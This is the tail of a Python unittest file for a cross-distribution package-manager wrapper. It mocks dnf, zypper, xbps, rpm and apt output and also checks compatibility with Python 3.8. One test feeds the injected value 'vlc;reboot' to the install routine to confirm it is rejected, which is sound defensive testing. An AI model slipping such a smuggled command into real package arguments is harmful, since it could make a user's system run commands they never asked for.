    "dnf -q": "vlc\tThe cross-platform open-source multimedia framework\nvlc-devel\tDevelopment files\n",
    "zypper -n": "S  | Name    | Summary                 | Type\n---+---------+-------------------------+--------\n   | vlc     | Graphical media player  | package\n",
    "xbps-query -Rs": "[-] vlc-3.0.21_5      Free and portable multimedia player\n",
    "xbps-query -o": "coreutils-9.5_1: /usr/bin/ls (regular file)\n", "xbps-query -p": "bash-5.2.37_1\n",
    "rpm -qf": "coreutils\n", "rpm -q": "5.2.37-1.fc43\n",
    "eopkg search": "vlc            - VLC media player\n",
    "apt-cache search": "vlc - multimedia player and streamer\nvlc-bin - binaries from VLC\n",
    "dpkg -S": "coreutils: /usr/bin/ls\n", "dpkg-query -W": "5.2.21-2ubuntu4",
}


class TestDistros(unittest.TestCase):
    def fake(self, rel, tools):
        from unittest import mock
        def which(*names):
            return next((f"/usr/bin/{n}" for n in names if n in tools), None)
        def out(argv, timeout=8, **kw):
            cmd = " ".join([os.path.basename(str(argv[0])), *map(str, argv[1:])])
            for k, v in ANSWERS.items():
                if cmd.startswith(k):
                    return v
            return ""
        return [mock.patch.object(system, "os_release", lambda: rel), mock.patch.object(system, "which", which),
                mock.patch.object(system, "out", out), mock.patch.object(system.os.path, "exists", lambda p: False)]

    def run_in(self, distro, fn):
        rel, tools, want = DISTROS[distro]
        patches = self.fake(rel, tools)
        for p in patches:
            p.start()
        try:
            return fn(system.PM.detect(), want)
        finally:
            for p in patches:
                p.stop()

    def test_elige_el_gestor(self):
        for d in DISTROS:
            with self.subTest(d):
                self.run_in(d, lambda pm, want: self.assertEqual(pm.name, want))

    def test_busca_y_entiende(self):
        for d in DISTROS:
            if DISTROS[d][2] in ("emerge", "nix"):
                continue
            with self.subTest(d):
                rows = self.run_in(d, lambda pm, _w: pm.search("vlc"))
                self.assertEqual(rows[0][0], "vlc", rows)
                self.assertTrue(all(not r[0].endswith(("-dev", "-devel")) for r in rows))

    def test_dueno_y_version(self):
        for d, path, owner, ver in (("Arch", "/usr/bin/ls", "coreutils", "5.2.037-1"), ("Alpine", "/bin/busybox", "busybox", "5.2.37-r0"),
                                    ("Void", "/usr/bin/ls", "coreutils", "5.2.37_1"), ("Fedora", "/usr/bin/ls", "coreutils", "5.2.37-1.fc43"),
                                    ("Debian", "/usr/bin/ls", "coreutils", "5.2.21-2ubuntu4")):
            with self.subTest(d):
                self.run_in(d, lambda pm, _w: (self.assertEqual(pm.owner(path), owner), self.assertEqual(pm.version("bash"), ver)))

    def test_ordenes_de_instalar(self):
        for d in DISTROS:
            with self.subTest(d):
                def check(pm, _w):
                    st = pm.install(["vlc"])
                    cmds = st.root or [st.argv]
                    self.assertEqual(cmds[-1][-1] if pm.name != "nix" else cmds[-1][-1], "vlc" if pm.name != "nix" else "nixpkgs#vlc")
                    with self.assertRaises(core.OmnisError):
                        pm.install(["vlc;reboot"])
                    try:
                        pm.install_file("/tmp/x.pkg")
                    except core.OmnisError:
                        pass   # managers without loose packages say so clearly
                    pm.remove("vlc")
                self.run_in(d, check)

    def test_desconocido_avisa(self):
        pm = system.PM("none")
        for call in (lambda: pm.install(["vlc"]), lambda: pm.remove("vlc"), lambda: pm.install_file("/tmp/a.deb")):
            with self.assertRaises(core.OmnisError):
                call()

# --------------------------------------------------------------------------- old Pythons (Ubuntu 20.04 has 3.8)
NEWER = {  # what does not exist in Python 3.8, and the version that brought it
    r"\.removeprefix\(|\.removesuffix\(": "3.9", r"\bfunctools\.cache\b|^from functools import .*\bcache\b": "3.9",
    r"\bzip\([^)]*strict=": "3.10", r"^\s*match .+:\s*$": "3.10", r"\btomllib\b": "3.11", r"datetime\.UTC\b": "3.11",
    r"\.is_relative_to\(": "3.9", r"\bmath\.lcm\b": "3.9", r"\.bit_count\(": "3.10", r"\bExceptionGroup\b|except\*": "3.11",
    r"\bfilter=[\"']data[\"']": "3.12", r"^\s*type \w+ =": "3.12", r"\bimport compression\b(?!.*except)": "3.14",
}


def fstring_reuse(path):
    """f-strings that reuse their own quote inside {…}: only valid since Python 3.12 (PEP 701)."""
    import tokenize
    if not hasattr(tokenize, "FSTRING_START"):
        return []
    bad, stack = [], []
    with open(path, "rb") as f:
        for tok in tokenize.tokenize(f.readline):
            if tok.type in (tokenize.STRING, tokenize.FSTRING_START):
                body = tok.string.lstrip("rRbBuUfF")
                q = body[:3] if body[:3] in ('"""', "\'\'\'") else body[:1]
                if any(len(o) == 1 and o == q[0] for o in stack):
                    bad.append(tok.start[0])
                if tok.type == tokenize.FSTRING_START:
                    stack.append(q)
            elif tok.type == tokenize.FSTRING_END and stack:
                stack.pop()
    return bad


class TestCompat(unittest.TestCase):
    FILES = sorted((ROOT / "backend").glob("*.py")) + [ROOT / "bin/omnis", Path(__file__)]

    def test_sintaxis_38(self):
        import ast
        for f in self.FILES:
            with self.subTest(f.name):
                ast.parse(f.read_text("utf-8"), str(f), feature_version=(3, 8))
                self.assertEqual(fstring_reuse(f), [], f"{f.name}: f-string reusing its quote (Python 3.12+)")

    def test_funciones_modernas(self):
        import re
        for f in self.FILES:
            if f.name in ("engine.py", "cleaner.py"):
                continue
            text = f.read_text("utf-8")
            for pat, ver in NEWER.items():
                if f.name == "test_omnis.py" and pat.startswith(r"\.remove"):
                    continue
                for m in re.finditer(pat, text, re.M):
                    line = text[:m.start()].count("\n") + 1
                    ctx = text[max(0, m.start() - 200):m.start()]
                    if "try:" in ctx[-120:] or "hasattr" in ctx or "version_info" in ctx:
                        continue   # guarded
                    self.fail(f"{f.name}:{line} needs Python {ver}: {m.group(0)!r}")


if __name__ == "__main__":
    unittest.main(verbosity=1)
